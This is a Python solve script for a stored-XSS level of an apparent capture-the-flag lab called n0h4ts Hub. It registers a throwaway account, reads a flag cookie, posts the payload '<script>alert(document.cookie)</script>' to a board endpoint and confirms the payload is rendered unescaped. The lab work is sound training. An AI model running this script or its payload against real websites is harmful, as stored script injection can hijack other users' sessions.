#!/usr/bin/env python3
"""
n0h4ts Hub — Level 2 (Stored XSS) solve script.
Posts a payload to the board, then fetches the board page to confirm
the payload is stored and rendered unescaped in the HTML response.
"""

import requests
import random
import string
import sys

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:9901"

s = requests.Session()

username = "solver_" + "".join(random.choices(string.ascii_lowercase, k=6))
password = "solvepass1"

r = s.post(f"{BASE}/api/auth/register", json={"username": username, "password": password})
r.raise_for_status()
print(f"[+] Registered as {username}")

flag_cookie = s.cookies.get("_k2")
print(f"[+] Flag 2 (from _k2 cookie): {flag_cookie}")

# Post the XSS payload to the board
payload = "<script>alert(document.cookie)</script>"
r = s.post(f"{BASE}/api/board", json={"content": payload})
r.raise_for_status()
print(f"[+] Posted payload: {payload}")
print(f"[+] Server response: {r.json()}")

# Fetch the board page — payload should be embedded unescaped
r = s.get(f"{BASE}/board")
if payload in r.text:
    print(f"[+] Confirmed: payload stored and rendered unescaped in GET /board response")
    print(f"[+] Any user loading the board will execute this script.")
else:
    print("[-] Payload not found in board response — something went wrong.")
